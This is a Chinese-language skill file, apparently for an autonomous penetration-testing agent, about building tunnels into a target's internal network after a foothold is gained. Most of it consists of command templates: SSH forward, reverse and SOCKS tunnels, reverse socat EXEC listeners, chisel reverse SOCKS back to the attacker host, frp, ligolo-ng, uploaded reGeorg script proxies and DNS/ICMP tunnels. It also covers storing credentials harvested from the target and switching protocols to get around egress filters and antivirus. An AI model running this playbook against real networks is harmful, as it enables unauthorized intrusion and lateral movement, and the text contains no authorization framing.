---
name: tunnel-pivot
description: 隧道、代理与端口转发清单：SSH -L/-R/-D、socat、chisel、frp、ligolo-ng、DNS/ICMP 隧道、reGeorg 类脚本代理、SOCKS 与多层代理链；把不可直达的内网服务变成可达通道，并与 patchright-cli --proxy / curl.exe 代理参数配合。
---

# 隧道、代理与端口转发（把不可直达变成可达）

本技能负责在攻击机与目标内网之间**建立通道**：正向/反向端口转发、SOCKS 代理、多层跳板与出站受限场景。SSRF 入口与元数据验证归 `ssrf-hunt`；通道建立后的内网主机/服务枚举与横向归 `internal-recon`；内网服务利用归 `internal-service`。判据：从当前环境经通道能稳定到达原本不可达的目标，并保留可复现命令。

## 激活条件（黑盒信号 → 立即加载，不等阶段推进）

- 只拿到 SSRF/命令执行/上传脚本，但只能发单次请求，需要访问内网段或内网管理面。
- 需要给 `patchright-cli`、`curl.exe`、Python 脚本或数据库客户端配置代理。
- 发现多层内网（跳板后方还有网段）、目标只能出站或只开放 80/443/DNS/ICMP。
- 已有凭据可登录跳板（SSH/RDP/WinRM/Web 管理面），需要把内网端口转出来。

判据与收口：三问按 `finding-gate`，终态断言按 `proof-first`，槽位/交接按 `chain-synth`，Windows 命令按 `win-exec`。

## 0. 先判断拓扑与可达方向

- 攻击机能否入站（有无公网监听地址/端口）；目标能否出站（HTTP/HTTPS/DNS/ICMP/TCP 哪些通）。
- 通道落点：目标可执行命令（RCE shell）、可上传脚本到 Web 目录、可 SSH 登录、或只有 SSRF 单次请求。
- 拓扑（攻击机 → 跳板 → 内网段/主机）与每层凭据写进 `record_fact`；新发现的代理入口/内网主机 `insert_assets` 登记。

## 1. SSH 隧道

| 需求 | 命令形态 | 说明 |
| --- | --- | --- |
| 本地转发 | `ssh -L <本地端口>:<内网主机>:<端口> user@<跳板>` | 访问攻击机 `127.0.0.1:<本地端口>` 即到内网 |
| 远程转发 | `ssh -R <攻击机端口>:<内网主机>:<端口> user@<跳板>` | 目标主动回连；看跳板 `AllowTcpForwarding`/`GatewayPorts` |
| 动态 SOCKS | `ssh -D 1080 -N -f user@<跳板>` | 全协议代理，配 `curl.exe`/`patchright-cli` |
| 多层跳板 | `ssh -J user1@跳板1 user2@跳板2` 或 `ProxyCommand` | 逐层记录凭据与端口 |

复用 `~/.ssh/config`、`-i` 私钥、agent forwarding；Windows 内置 OpenSSH 客户端可用，也可用 plink；密码/密钥来自凭据槽位（来源可解码自 `internal-recon` / `cred-hunt`）。

## 2. 端口转发与通用代理工具

- **socat**：`socat TCP-LISTEN:8080,fork TCP:<内网主机>:80`；反向用 `EXEC`/`OPENSSL`；Windows 无 socat 时用 Python socket 转发脚本（落 `.py`）。
- **chisel**：服务端 `chisel server -p 8080 --reverse`，客户端 `chisel client http://<攻击机>:8080 R:socks` 或 `R:0.0.0.0:8081:<内网主机>:80`；走 HTTP，适合只允许 80/443 出站。
- **frp**：frps/frpc 配置 `tcp`/`socks5`/`http` 代理，适合持久通道。
- **ligolo-ng**：proxy + agent，建 TUN 接口后加路由（Windows：`route add` / `New-NetRoute`），适合全协议内网。
- **脚本代理**：reGeorg/Neo-reGeorg 类上传脚本代理（上传脚本到 Web 目录 → 本地起 SOCKS/HTTP 代理；上传点验证归 `upload-hunt`）、WebSocket 隧道。
- **DNS/ICMP 隧道**：DNS（iodine/dnscat2 思路）、ICMP（ping 允许时）；慢且不适合浏览器，先转本地 SOCKS/HTTP 再给工具用。
- **SSRF 请求代理化**：gopher 构造单次 TCP 请求归 `ssrf-hunt`；需要持续通道时优先找 RCE/上传/SSH 落点。

## 3. 多层代理链与端口

- 代理链：proxychains 思路（`proxychains.conf` 多跳）、`ssh -J`、socat/chisel/ligolo 逐层串联；每层记录入口、监听端口、凭据、协议，上一层未验活不建下一层。
- 端口映射：正向（攻击机可直连目标）、反向（目标主动连出）、回环转发（内网服务只监听 127.0.0.1 时通过跳板转出）。
- 端口冲突/占用：换本地端口并写进交接；通道进程记录 PID/日志路径，退出时保留或留档（按 `weaponize` 复现需要）。

## 4. 与工具配合

- `curl.exe`：`curl.exe --proxy socks5h://127.0.0.1:1080 http://<内网主机>/`、`curl.exe -x http://127.0.0.1:8080 ...`。
- `patchright-cli`：按该技能传代理参数（`--proxy` 或对应配置）让浏览器经 SOCKS/HTTP 代理访问内网管理面。
- Python：`requests`/`httpx` 的 `proxies`/`proxy` 参数；数据库/RDP/SSH 客户端先本地转发再连 `127.0.0.1:<本地端口>`。
- Windows PowerShell：长驻进程落 `.ps1`/`.py` 启动并记录 PID，用 `Test-NetConnection 127.0.0.1 -Port <本地端口>` 与经代理的 `curl.exe` 验活。

## 5. 验证、槽位与交接

- 通道成立判据：经通道请求内网目标返回预期响应（状态码/响应特征/内网服务页面），`[C级]` 证据写清监听命令、代理参数、目标 URL 与返回片段；只有本地端口监听不算。
- `[槽位:network]`：可达内网网段/主机/端口、代理入口（类型、地址、端口、认证）；`[槽位:credential]`：建立通道所用凭据；`[交接]` 写清通道类型、入口、退出方式、下一环应做。
- `record_fact` 的 detail 以 `[C级]`/`[W级]` 开头（分级按 `finding-gate`）；缺口写 fact 由 planner `add_intent`（`parent_ids` 指向该 fact 节点 id）；交付按 `weaponize`。

## 6. 边界与误判

- `ssrf-hunt` 负责 SSRF 入口、协议走私与云元数据；本技能不重复测 SSRF 参数。
- `internal-recon` 负责通道建立后的内网主机/服务枚举与凭据复用横向；本技能不重复枚举。
- 本地监听成功 ≠ 目标侧可达：必须从工具侧经代理实测到内网响应。
- 代理只对支持它的工具生效（DNS/ICMP 隧道先转 SOCKS/HTTP；浏览器/数据库需要对应代理类型）。
- 出站白名单/杀软/端口占用导致断链 → 换协议或端口（443/80/53）或换落点，不重复重试同一形态（`proof-first`）。

```
[ ] 拓扑、方向（入站/出站）与每层凭据已落 fact
[ ] 通道已用工具侧请求验证到达内网目标（非仅本地监听）
[ ] 代理参数与复现命令已写进 fact / 交接
[ ] 通道入口与可达内网资产已 insert_assets 并打 [槽位:network]
[ ] 断链原因已记录，换协议/端口而非重复重试
[ ] 交接段写清退出方式与下一环，finding 按 finding-gate，交付按 weaponize
```
